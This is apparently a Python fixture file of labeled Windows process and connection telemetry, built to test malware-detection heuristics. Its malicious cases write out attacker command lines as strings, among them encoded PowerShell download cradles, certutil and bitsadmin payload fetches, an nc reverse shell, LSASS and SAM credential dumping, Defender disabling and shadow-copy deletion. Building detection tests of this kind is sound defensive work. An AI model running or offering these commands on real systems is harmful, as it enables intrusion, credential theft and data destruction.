"""Labeled test telemetry. TEXT ONLY: command lines and process records that describe behaviour, built from
public detection knowledge (documentation-range IPs 198.51.100.x / 203.0.113.x, harmless payloads). Nothing here
is executed; the rules only read these strings.
"""
import base64
import copy

SYS32 = "C:\\Windows\\System32\\"
SYSTEM_NAMES = {"svchost.exe", "lsass.exe", "csrss.exe", "winlogon.exe", "services.exe", "smss.exe", "wininit.exe",
                "spoolsv.exe", "taskhostw.exe", "conhost.exe", "dllhost.exe", "rundll32.exe", "regsvr32.exe", "cmd.exe",
                "wscript.exe", "cscript.exe", "mshta.exe", "certutil.exe", "bitsadmin.exe", "wmic.exe", "schtasks.exe",
                "reg.exe", "net.exe", "msiexec.exe", "netsh.exe", "vssadmin.exe", "wevtutil.exe", "sc.exe", "wmiprvse.exe",
                "wsmprovhost.exe", "notepad.exe", "calc.exe", "mspaint.exe", "sshd.exe", "curl.exe", "msra.exe", "mstsc.exe"}
_pid = [1000]


def default_path(name):
    n = name.lower()
    if n == "explorer.exe":
        return "C:\\Windows\\explorer.exe"
    if n == "powershell.exe":
        return SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"
    if n in SYSTEM_NAMES:
        return SYS32 + name
    return "C:\\Program Files\\App\\" + name


def P(name, cmd=None, ppid=4, path=None, sig="Valid", orig=None):
    _pid[0] += 1
    return {"pid": _pid[0], "ppid": ppid, "name": name, "path": default_path(name) if path is None else path,
            "cmdline": cmd if cmd is not None else name, "sig": sig, "publisher": None, "orig": orig}


def C(pid, raddr, rport, state="Established", laddr="192.168.1.20", lport=50000):
    return {"pid": pid, "state": state, "laddr": laddr, "lport": lport, "raddr": raddr, "rport": rport}


def L(pid, port, laddr="0.0.0.0"):
    return {"pid": pid, "state": "Listen", "laddr": laddr, "lport": port, "raddr": "0.0.0.0", "rport": 0}


def b64(text):
    return base64.b64encode(text.encode("utf-16-le")).decode()


def case(id, label, tech, procs, conns=(), autoruns=(), note="", known_miss=False):
    return {"id": id, "label": label, "technique": tech, "note": note, "known_miss": known_miss,
            "snapshot": {"processes": procs, "connections": list(conns), "autoruns": list(autoruns)}}


def build():
    cases = []
    add = cases.append
    # =========================== benign ===========================
    exp = P("explorer.exe")
    chrome = P("chrome.exe", ppid=exp["pid"], path="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe")
    rend = P("chrome.exe", "chrome.exe --type=renderer", ppid=chrome["pid"], path=chrome["path"])
    add(case("b01", "benign", "-", [exp, chrome, rend], [C(chrome["pid"], "142.250.80.46", 443)], note="browser with renderer + https"))
    add(case("b02", "benign", "-", [exp, P("powershell.exe", "powershell.exe", ppid=exp["pid"])], note="interactive PowerShell"))
    add(case("b03", "benign", "-", [P("powershell.exe", "powershell.exe -NoProfile -File C:\\Scripts\\backup.ps1")], note="scripted admin task"))
    add(case("b04", "benign", "-", [P("powershell.exe", "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\tools\\build.ps1")], note="bypass alone"))
    add(case("b05", "benign", "-", [P("certutil.exe", "certutil -hashfile C:\\data\\file.iso SHA256")], note="certutil hashing"))
    add(case("b06", "benign", "-", [P("certutil.exe", "certutil -addstore -f Root C:\\certs\\corp.cer")], note="certutil cert install"))
    add(case("b07", "benign", "-", [P("bitsadmin.exe", "bitsadmin /list /allusers")], note="bitsadmin list"))
    add(case("b08", "benign", "-", [P("msiexec.exe", "msiexec /i C:\\installers\\app.msi /qn")], note="local msi install"))
    add(case("b09", "benign", "-", [P("rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL")], note="control panel"))
    add(case("b10", "benign", "-", [P("svchost.exe", "svchost.exe -k netsvcs -p")], note="real svchost"))
    code = P("Code.exe", path="C:\\Users\\u\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe")
    add(case("b11", "benign", "-", [code, P("cmd.exe", "cmd.exe /c npm run build", ppid=code["pid"])], note="VS Code runs npm"))
    add(case("b12", "benign", "-", [P("Teams.exe", path="C:\\Users\\u\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe")], note="signed app in AppData"))
    disc = P("Discord.exe", path="C:\\Users\\u\\AppData\\Local\\Discord\\app-1.0.9\\Discord.exe")
    add(case("b13", "benign", "-", [disc], [C(disc["pid"], "162.159.135.232", 443)], note="signed Discord"))
    py = P("python.exe", "python.exe -m pip install requests", path="C:\\Users\\u\\AppData\\Local\\Programs\\Python\\Python313\\python.exe")
    add(case("b14", "benign", "-", [py], [C(py["pid"], "151.101.0.223", 443)], note="pip to PyPI"))
    oll = P("ollama.exe", path="C:\\Users\\u\\AppData\\Local\\Programs\\Ollama\\ollama.exe")
    add(case("b15", "benign", "-", [oll], [L(oll["pid"], 11434, "127.0.0.1")], note="loopback listener"))
    node = P("node.exe", path="C:\\Program Files\\nodejs\\node.exe")
    add(case("b16", "benign", "-", [node], [L(node["pid"], 3000)], note="dev server, all interfaces, signed"))
    add(case("b17", "benign", "-", [P("wmic.exe", "wmic cpu get name")], note="wmic query"))
    add(case("b18", "benign", "-", [P("schtasks.exe", "schtasks /query /fo LIST")], note="schtasks query"))
    add(case("b19", "benign", "-", [P("reg.exe", "reg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run")], note="reg query run key"))
    add(case("b20", "benign", "-", [P("net.exe", "net user")], note="net user list"))
    add(case("b21", "benign", "-", [P("curl.exe", "curl.exe https://api.github.com/repos/x/y")], note="curl to an API"))
    add(case("b22", "benign", "-", [P("powershell.exe", "powershell.exe -NoProfile -Command \"Get-Process | Where-Object Name -eq chrome\"")], note="process query"))
    add(case("b23", "benign", "-", [P("powershell.exe", "powershell.exe -Command \"Invoke-WebRequest https://example.com/data.json -OutFile data.json\"")],
             note="web download of data"))
    mst = P("mstsc.exe")
    add(case("b24", "benign", "-", [mst], [C(mst["pid"], "198.51.100.20", 3389)], note="outbound RDP client"))
    ol = P("outlook.exe", path="C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE")
    add(case("b25", "benign", "-", [ol, P("splwow64.exe", ppid=ol["pid"])], note="Outlook child"))
    add(case("b26", "benign", "-", [P("AnyDesk.exe", path="C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe")], note="IT-approved remote tool (review)"))
    svc = P("services.exe")
    add(case("b27", "benign", "-", [svc, P("cmd.exe", "cmd.exe /c C:\\scripts\\nightly.bat", ppid=svc["pid"])], note="service-run batch job"))
    add(case("b28", "benign", "-", [P("schtasks.exe", "schtasks /create /tn Backup /tr C:\\scripts\\backup.bat /sc daily")], note="admin schedules a task"))
    add(case("b29", "benign", "-", [P("netsh.exe", "netsh advfirewall show allprofiles")], note="firewall query"))
    add(case("b30", "benign", "-", [P("vssadmin.exe", "vssadmin list shadows")], note="list shadow copies"))
    spot = P("Spotify.exe", path="C:\\Users\\u\\AppData\\Roaming\\Spotify\\Spotify.exe")
    add(case("b31", "benign", "-", [spot], [C(spot["pid"], "35.186.224.25", 443)], note="signed app in Roaming"))
    add(case("b32", "benign", "-", [P("7z.exe", "7z.exe a backup.zip C:\\Users\\u\\Documents\\project", path="C:\\Program Files\\7-Zip\\7z.exe")], note="user archives own project"))
    # benign traps for the data-theft rules (added with them, before re-measuring)
    add(case("b33", "benign", "-", [P("robocopy.exe", "robocopy C:\\Users\\u\\Documents D:\\Backup\\Documents /MIR", path=SYS32 + "robocopy.exe")], note="real backup to D:"))
    add(case("b34", "benign", "-", [P("curl.exe", "curl -F file=@report.pdf https://api.company.example/upload")], note="upload to own API"))
    add(case("b35", "benign", "-", [P("sqlite3.exe", "sqlite3.exe C:\\dev\\app.db \"select * from users\"", path="C:\\Tools\\sqlite3.exe")], note="dev queries own DB"))
    add(case("b36", "benign", "-", [P("powershell.exe", "powershell.exe Get-ChildItem C:\\Projects -Recurse -Filter *.py")], note="code search"))
    add(case("b37", "benign", "-", [P("7z.exe", "7z.exe a -pMyPass C:\\Users\\u\\Documents\\taxes.7z C:\\Users\\u\\Documents\\taxes", path="C:\\Program Files\\7-Zip\\7z.exe")],
             note="password archive kept in Documents"))
    add(case("b38", "benign", "-", [P("git.exe", "git.exe push origin main", path="C:\\Program Files\\Git\\cmd\\git.exe")], note="git push"))
    add(case("b39", "benign", "-", [P("powershell.exe", "powershell.exe Get-ChildItem C:\\Users\\u\\Documents -Recurse -Filter *.pdf | Measure-Object")], note="count own PDFs"))
    # =========================== malicious ===========================
    word = P("WINWORD.EXE", path="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE")
    enc = b64("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')")
    add(case("m01", "malicious", "T1566.001", [word, P("powershell.exe", f"powershell.exe -nop -w hidden -enc {enc}", ppid=word["pid"])], note="macro dropper"))
    add(case("m02", "malicious", "T1059.001", [P("powershell.exe", f"powershell.exe -NoProfile \u2013EncodedCommand {enc}")], note="en-dash parameter"))
    add(case("m03", "malicious", "T1059.001", [P("powershell.exe", "powershell.exe -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')\"")], note="IEX cradle"))
    add(case("m04", "malicious", "T1105", [P("certutil.exe", "certutil.exe -urlcache -f http://198.51.100.7/a.exe a.exe")]))
    add(case("m05", "malicious", "T1105", [P("certutil.exe", "c^e^r^t^u^t^i^l -urlcache -f http://198.51.100.7/a.exe a.exe")], note="caret obfuscation"))
    add(case("m06", "malicious", "T1197", [P("bitsadmin.exe", "bitsadmin /transfer j /download /priority high http://198.51.100.7/a.exe C:\\Users\\Public\\a.exe")]))
    add(case("m07", "malicious", "T1218.005", [P("mshta.exe", "mshta.exe http://198.51.100.7/a.hta")]))
    add(case("m08", "malicious", "T1218.010", [P("regsvr32.exe", "regsvr32 /s /n /u /i:http://198.51.100.7/a.sct scrobj.dll")]))
    add(case("m09", "malicious", "T1218.011", [P("rundll32.exe", "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";alert(1)")]))
    wm = P("WmiPrvSE.exe", path=SYS32 + "wbem\\WmiPrvSE.exe")
    add(case("m10", "malicious", "T1047", [wm, P("cmd.exe", "cmd.exe /Q /c whoami", ppid=wm["pid"])], note="remote WMI exec"))
    wsm = P("wsmprovhost.exe")
    add(case("m11", "malicious", "T1021.006", [wsm, P("powershell.exe", "powershell.exe -NoLogo", ppid=wsm["pid"])], note="remote PowerShell"))
    ps = P("PSEXESVC.exe", path="C:\\Windows\\PSEXESVC.exe")
    add(case("m12", "malicious", "T1569.002", [ps, P("cmd.exe", "cmd.exe", ppid=ps["pid"])], note="PsExec service"))
    add(case("m13", "malicious", "T1569.002", [P("psexec.exe", "psexec.exe \\\\10.0.0.5 -s cmd", path="C:\\Tools\\psexec.exe")]))
    add(case("m14", "malicious", "T1047", [P("wmic.exe", "wmic /node:10.0.0.5 process call create \"cmd /c calc\"")]))
    add(case("m15", "malicious", "T1021.006", [P("powershell.exe", "powershell.exe Invoke-Command -ComputerName SRV01 -ScriptBlock {whoami}")]))
    add(case("m16", "malicious", "T1053.005", [P("schtasks.exe", "schtasks /s SRV01 /create /tn x /tr cmd.exe /sc once /st 00:00")]))
    sh = P("cmd.exe", "cmd.exe")
    add(case("m17", "malicious", "T1059", [sh], [C(sh["pid"], "198.51.100.9", 4444)], note="reverse shell"))
    pw = P("powershell.exe", "powershell.exe")
    add(case("m18", "malicious", "T1059", [pw], [C(pw["pid"], "198.51.100.9", 443)], note="PowerShell to the internet"))
    nc = P("nc.exe", "nc.exe -e cmd.exe 198.51.100.9 4444", path="C:\\Users\\Public\\nc.exe", sig="NotSigned")
    add(case("m19", "malicious", "T1059", [nc], [C(nc["pid"], "198.51.100.9", 4444)]))
    add(case("m20", "malicious", "T1036.005", [P("svchost.exe", "svchost.exe", path="C:\\Users\\Public\\svchost.exe", sig="NotSigned")]))
    add(case("m21", "malicious", "T1036.005", [P("scvhost.exe", "scvhost.exe", path=SYS32 + "scvhost.exe", sig="NotSigned")], note="typo-squat name"))
    add(case("m22", "malicious", "T1036.005", [P("lsass.exe", "lsass.exe", path="C:\\Users\\u\\AppData\\Local\\Temp\\lsass.exe", sig="NotSigned")]))
    add(case("m23", "malicious", "T1036.005", [P("svch0st.exe", "svch0st.exe", path=SYS32 + "svch0st.exe", sig="NotSigned")], note="leet name"))
    add(case("m24", "malicious", "T1036.003", [P("cu.exe", "cu.exe -f a b", path="C:\\Users\\Public\\cu.exe", sig="Valid", orig="CertUtil.exe")], note="renamed certutil, benign-looking args"))
    ad = P("anydesk.exe", path="C:\\Users\\u\\Downloads\\anydesk.exe", sig="NotSigned")
    add(case("m25", "malicious", "T1219", [ad], note="remote tool from Downloads"))
    add(case("m26", "malicious", "T1219", [P("ngrok.exe", "ngrok.exe tcp 3389", path="C:\\Users\\u\\AppData\\Local\\Temp\\ngrok.exe", sig="NotSigned")], note="tunnel to RDP"))
    add(case("m27", "malicious", "T1572", [P("plink.exe", "plink.exe -R 3389:127.0.0.1:3389 user@198.51.100.9", path="C:\\Users\\Public\\plink.exe", sig="NotSigned")]))
    inv = P("invoice_scan.exe", path="C:\\Users\\u\\Downloads\\invoice_scan.exe", sig="NotSigned")
    add(case("m28", "malicious", "T1071", [inv], [C(inv["pid"], "203.0.113.50", 8443)], note="unsigned download beaconing out"))
    bd = P("update.exe", path="C:\\Users\\Public\\update.exe", sig="NotSigned")
    add(case("m29", "malicious", "T1571", [bd], [L(bd["pid"], 4444)], note="backdoor listener"))
    add(case("m30", "malicious", "T1053.005", [P("schtasks.exe", f"schtasks /create /tn upd /tr \"powershell -w hidden -enc {enc}\" /sc onlogon")]))
    add(case("m31", "malicious", "T1547.001", [P("reg.exe", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d C:\\Users\\Public\\x.exe")]))
    add(case("m32", "malicious", "T1547.001", [], autoruns=[{"kind": "RunKey", "name": "Updater", "command": "C:\\Users\\u\\AppData\\Roaming\\upd\\upd.exe"}]))
    add(case("m33", "malicious", "T1543.003", [P("sc.exe", "sc create evil binpath= C:\\Users\\Public\\x.exe start= auto")]))
    add(case("m34", "malicious", "T1562.001", [P("powershell.exe", "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true")]))
    add(case("m35", "malicious", "T1562.001", [P("powershell.exe", "powershell.exe Add-MpPreference -ExclusionPath C:\\Users\\Public")]))
    add(case("m36", "malicious", "T1562.004", [P("netsh.exe", "netsh advfirewall set allprofiles state off")]))
    add(case("m37", "malicious", "T1070.001", [P("wevtutil.exe", "wevtutil cl Security")]))
    add(case("m38", "malicious", "T1490", [P("vssadmin.exe", "vssadmin delete shadows /all /quiet")]))
    add(case("m39", "malicious", "T1490", [P("bcdedit.exe", "bcdedit /set {default} recoveryenabled No", path=SYS32 + "bcdedit.exe")]))
    add(case("m40", "malicious", "T1003.001", [P("rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\l.dmp full")]))
    add(case("m41", "malicious", "T1003.002", [P("reg.exe", "reg save HKLM\\SAM C:\\Temp\\sam.save")]))
    add(case("m42", "malicious", "T1021.001", [P("reg.exe", "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f")]))
    add(case("m43", "malicious", "T1562.004", [P("netsh.exe", "netsh advfirewall firewall add rule name=rdp dir=in action=allow protocol=TCP localport=3389")]))
    add(case("m44", "malicious", "T1021.006", [P("powershell.exe", "powershell.exe Enable-PSRemoting -Force")]))
    add(case("m45", "malicious", "T1136.001", [P("net.exe", "net user hacker P@ss1 /add")]))
    add(case("m46", "malicious", "T1098", [P("net.exe", "net localgroup administrators hacker /add")]))
    add(case("m47", "malicious", "T1090", [P("netsh.exe", "netsh interface portproxy add v4tov4 listenport=8080 connectaddress=10.0.0.9 connectport=3389")]))
    add(case("m48", "malicious", "T1059", [P("wscript.exe", "wscript.exe C:\\Users\\u\\AppData\\Local\\Temp\\invoice.js")], note="script from Temp"))
    ex = P("EXCEL.EXE", path="C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE")
    add(case("m49", "malicious", "T1566.001", [ex, P("wscript.exe", "wscript.exe x.vbs", ppid=ex["pid"])]))
    chr_ = P("chrome.exe", path="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe")
    add(case("m50", "malicious", "T1189", [chr_, P("powershell.exe", "powershell.exe", ppid=chr_["pid"])], note="browser spawns PowerShell"))
    npd = P("notepad.exe")
    add(case("m51", "malicious", "T1055", [npd], [C(npd["pid"], "198.51.100.30", 443)], note="notepad talking to the internet"))
    # ---- documented misses: evasions the heuristics cannot see without evaluation, memory or network content
    add(case("x01", "malicious", "T1059.003", [P("cmd.exe", "cmd.exe /c %comspec:~0,3%d.exe /c whoami")], known_miss=True, note="env-var substring obfuscation"))
    add(case("x02", "malicious", "T1127.001", [P("MSBuild.exe", "MSBuild.exe C:\\Users\\Public\\p.xml", path="C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe")],
             known_miss=True, note="signed build tool runs an inline task"))
    node = P("node.exe", "node.exe C:\\Users\\Public\\s.js", path="C:\\Program Files\\nodejs\\node.exe")
    add(case("x03", "malicious", "T1059.007", [node], [C(node["pid"], "198.51.100.9", 443)], known_miss=True, note="reverse shell inside signed node"))
    py = P("python.exe", "python.exe -c \"import socket\"", path="C:\\Python313\\python.exe")
    add(case("x04", "malicious", "T1059.006", [py], [C(py["pid"], "198.51.100.9", 443)], known_miss=True, note="reverse shell inside signed python"))
    return cases


def fresh():
    return copy.deepcopy(build())
